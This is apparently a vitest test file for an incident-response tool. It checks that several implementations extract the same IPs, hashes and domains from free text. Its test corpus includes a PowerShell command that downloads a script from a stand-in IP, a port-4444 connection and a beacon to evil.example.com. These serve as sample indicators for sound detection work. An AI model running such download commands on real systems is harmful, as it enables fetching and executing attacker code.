// #3456: the free-text indicator rules shared by the IOC list's text scraper, the Hunt Workbench
// `ioc` reader and the case SQLite worker's `iocText` index. The worker runs a mirror of the rules
// (caseSqliteWorkerTextIoc.ts); the parity block below runs that fragment in a VM against the
// TypeScript function so the index and the reader can never disagree on a value.
import { describe, it, expect } from "vitest";
import { runInNewContext } from "node:vm";
import { textIndicatorValues } from "../../src/analysis/textIndicatorValues.js";
import { textIocs, type SiemIoc } from "../../src/analysis/siemImport.js";
import { TEXT_IOC_WORKER_SOURCE } from "../../src/analysis/caseSqliteWorkerTextIoc.js";

const SHA256 = "a".repeat(63) + "b";
const MD5 = "0123456789abcdef0123456789abcdef";
const SHA1 = "0123456789abcdef0123456789abcdef01234567";

const CORPUS = [
  'powershell -c "iwr http://198.51.100.23/a.ps1"',
  "connection from 203.0.113.7:4444 to 198.51.100.200",
  "10.0.0.12 talked to 10.0.0.1",
  "loopback 127.0.0.1 and 0.0.0.0 and 255.255.255.255",
  "$script:ModuleVersion = '10.1.0.0' then 198.51.100.9",
  "octet overflow 999.1.1.1 and leading zero 010.0.0.1",
  "four parts 10.0.0.1.5 and 9999.10.0.0.1",
  `hashes ${SHA256.toUpperCase()} ${MD5} ${SHA1}`,
  `md5 inside sha256 ${SHA256}`,
  "beacon to evil.example.com and https://cdn.example.org/x",
  "files payload.exe report.json History.db",
  "using namespace System.Net; [System.IO]::Path; Microsoft.NET",
  "C:\\Windows\\Microsoft.NET\\Framework64 and \\\\fileserver.example.com\\share",
  "user admin@corp.example.com logged in",
  "host dc01.example.corp and printer.example.local and site.example.lan",
  "aes.iv proc.id name.co.id",
  "artifacts.precondition DetectRaptor.Windows.Detection.Amcache",
  "",
];

type TextIocFn = (text: string) => string[];

function workerTextIocValues(): TextIocFn {
  const sandbox: Record<string, unknown> = {};
  runInNewContext(`${TEXT_IOC_WORKER_SOURCE}\nthis.textIocValuesOf = textIocValuesOf;`, sandbox);
  const fn = sandbox.textIocValuesOf as TextIocFn;
  // A VM array has its own Array prototype; copy it so toEqual compares values only.
  return (text) => [...fn(text)];
}

describe("textIndicatorValues (#3456)", () => {
  it("extracts an IP named only inside a URL in a command line", () => {
    expect(textIndicatorValues('powershell -c "iwr http://198.51.100.23/a.ps1"')).toContain("198.51.100.23");
  });

  it("extracts whole addresses only: 10.0.0.12 never yields 10.0.0.1", () => {
    expect(textIndicatorValues("10.0.0.12 only")).toEqual(["10.0.0.12"]);
  });

  it("lower-cases hashes and keeps an MD5 query from matching inside a SHA-256", () => {
    expect(textIndicatorValues(`h ${SHA256.toUpperCase()}`)).toEqual([SHA256]);
    expect(textIndicatorValues(`h ${SHA256}`)).not.toContain(SHA256.slice(0, 32));
  });

  it("stores the full domain, not a parent of it", () => {
    const values = textIndicatorValues("beacon to evil.example.com");
    expect(values).toEqual(["evil.example.com"]);
  });

  it("drops loopback, 0.0.0.0, version strings and invalid quads", () => {
    expect(textIndicatorValues("127.0.0.1 0.0.0.0 999.1.1.1 010.0.0.1 version 10.1.0.0")).toEqual([]);
  });

  it("matches the IOC list's text scraper for every hash, IP and domain", () => {
    for (const text of CORPUS) {
      const sink = new Map<string, SiemIoc>();
      textIocs(text, sink);
      const listed = [...sink.values()]
        .filter((ioc) => ["hash", "ip", "domain", "other"].includes(ioc.type))
        .map((ioc) => ioc.value);
      expect(new Set(textIndicatorValues(text)), text).toEqual(new Set(listed));
    }
  });

  it("the worker fragment's mirror returns exactly the same values", () => {
    const worker = workerTextIocValues();
    for (const text of CORPUS) {
      expect(worker(text).sort(), text).toEqual(textIndicatorValues(text).sort());
    }
  });
});
